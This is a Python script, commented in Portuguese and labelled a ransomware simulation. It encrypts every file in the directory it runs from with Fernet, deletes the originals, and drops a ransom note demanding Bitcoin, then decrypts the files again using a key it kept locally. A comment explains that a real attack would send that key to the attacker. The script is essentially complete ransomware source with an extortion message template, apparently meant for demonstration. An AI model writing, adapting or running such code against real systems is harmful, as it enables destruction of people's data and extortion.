import os
from cryptography.fernet import Fernet

# 1. Geração da Chave
# Em um ataque real, esta chave seria enviada para o atacante e deletada localmente.
# Aqui, a salvamos para fins de demonstração e descriptografia.
def generate_key():
    key = Fernet.generate_key()
    with open("chave.key", "wb") as key_file:
        key_file.write(key)
    return key

# 2. Carregamento da Chave
def load_key():
    return open("chave.key", "rb").read()

# 3. Criptografia de Arquivos
def encrypt_files(files, key):
    f = Fernet(key)
    for file in files:
        # Ignora o próprio script, a chave e a nota de resgate
        if file in ["ransomware_simulado.py", "chave.key", "LEIA_ME_RESGATE.txt"] or file.endswith(".encrypted"):
            continue
        
        try:
            with open(file, "rb") as file_to_encrypt:
                file_data = file_to_encrypt.read()
            
            encrypted_data = f.encrypt(file_data)
            
            with open(file + ".encrypted", "wb") as encrypted_file:
                encrypted_file.write(encrypted_data)
                
            os.remove(file) # Deleta o arquivo original
        except Exception as e:
            print(f"Erro ao criptografar {file}: {e}")

# 4. Descriptografia de Arquivos
def decrypt_files(files, key):
    f = Fernet(key)
    for file in files:
        if not file.endswith(".encrypted"):
            continue
            
        try:
            with open(file, "rb") as encrypted_file:
                encrypted_data = encrypted_file.read()
                
            decrypted_data = f.decrypt(encrypted_data)
            
            original_file_name = file[:-10] # Remove a extensão ".encrypted"
            with open(original_file_name, "wb") as decrypted_file:
                decrypted_file.write(decrypted_data)
                
            os.remove(file) # Deleta o arquivo criptografado
        except Exception as e:
            print(f"Erro ao descriptografar {file}: {e}")

# 5. Mensagem de Resgate
def create_ransom_note():
    note = """
    ===================================================================
    !!! SEUS ARQUIVOS FORAM CRIPTOGRAFADOS !!!
    
    Todos os seus documentos, fotos e outros arquivos importantes foram
    criptografados usando um algoritmo de criptografia forte.
    
    Para recuperar seus dados, você deve pagar 1 Bitcoin para o endereço:
    1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
    
    Após o pagamento, envie um e-mail para recovery@simulacao.com com o
    comprovante e a chave de descriptografia será enviada.
    
    NÃO TENTE DESCRIPTOGRAFAR POR CONTA PRÓPRIA, ISSO PODE DESTRUIR SEUS DADOS.
    ===================================================================
    """
    with open("LEIA_ME_RESGATE.txt", "w") as note_file:
        note_file.write(note)

# 6. Simulação do Ataque
def attack_simulation():
    print("--- SIMULAÇÃO DE ATAQUE RANSOMWARE INICIADA ---")
    
    # 1. Gerar chave e salvar (simulação)
    key = generate_key()
    print(f"Chave de criptografia gerada e salva em 'chave.key'.")
    
    # 2. Listar arquivos para criptografar
    files_to_encrypt = [f for f in os.listdir('.') if os.path.isfile(f)]
    
    # 3. Criptografar
    print(f"Criptografando {len(files_to_encrypt) - 3} arquivos...") # -3 para ignorar o script, a chave e a nota
    encrypt_files(files_to_encrypt, key)
    print("Criptografia concluída. Arquivos originais deletados.")
    
    # 4. Criar nota de resgate
    create_ransom_note()
    print("Nota de resgate 'LEIA_ME_RESGATE.txt' criada.")
    print("--- SIMULAÇÃO DE ATAQUE RANSOMWARE CONCLUÍDA ---")

# 7. Simulação da Recuperação
def recovery_simulation():
    print("\n--- SIMULAÇÃO DE RECUPERAÇÃO DE DADOS INICIADA ---")
    
    # 1. Carregar chave (simulação do atacante enviando a chave)
    try:
        key = load_key()
    except FileNotFoundError:
        print("Erro: Chave de descriptografia 'chave.key' não encontrada.")
        return
        
    # 2. Listar arquivos criptografados
    files_to_decrypt = [f for f in os.listdir('.') if os.path.isfile(f)]
    
    # 3. Descriptografar
    encrypted_count = len([f for f in files_to_decrypt if f.endswith(".encrypted")])
    print(f"Descriptografando {encrypted_count} arquivos...")
    decrypt_files(files_to_decrypt, key)
    print("Descriptografia concluída. Arquivos criptografados deletados.")
    
    # 4. Limpar nota de resgate e chave
    if os.path.exists("LEIA_ME_RESGATE.txt"):
        os.remove("LEIA_ME_RESGATE.txt")
        print("Nota de resgate removida.")
    if os.path.exists("chave.key"):
        os.remove("chave.key")
        print("Chave de descriptografia removida.")
    
    print("--- SIMULAÇÃO DE RECUPERAÇÃO DE DADOS CONCLUÍDA ---")

if __name__ == "__main__":
    # Limpar arquivos de teste antigos (se existirem)
    if os.path.exists("file1.txt.encrypted"): os.remove("file1.txt.encrypted")
    if os.path.exists("file2.txt.encrypted"): os.remove("file2.txt.encrypted")
    if os.path.exists("password.txt.encrypted"): os.remove("password.txt.encrypted")
    if os.path.exists("chave.key"): os.remove("chave.key")
    if os.path.exists("LEIA_ME_RESGATE.txt"): os.remove("LEIA_ME_RESGATE.txt")
    
    # Recriar arquivos de teste
    with open("file1.txt", "w") as f: f.write("Este é o arquivo de texto secreto 1.")
    with open("file2.txt", "w") as f: f.write("Dados importantes do projeto.")
    with open("password.txt", "w") as f: f.write("Senha_antiga_123")
    
    attack_simulation()
    recovery_simulation()
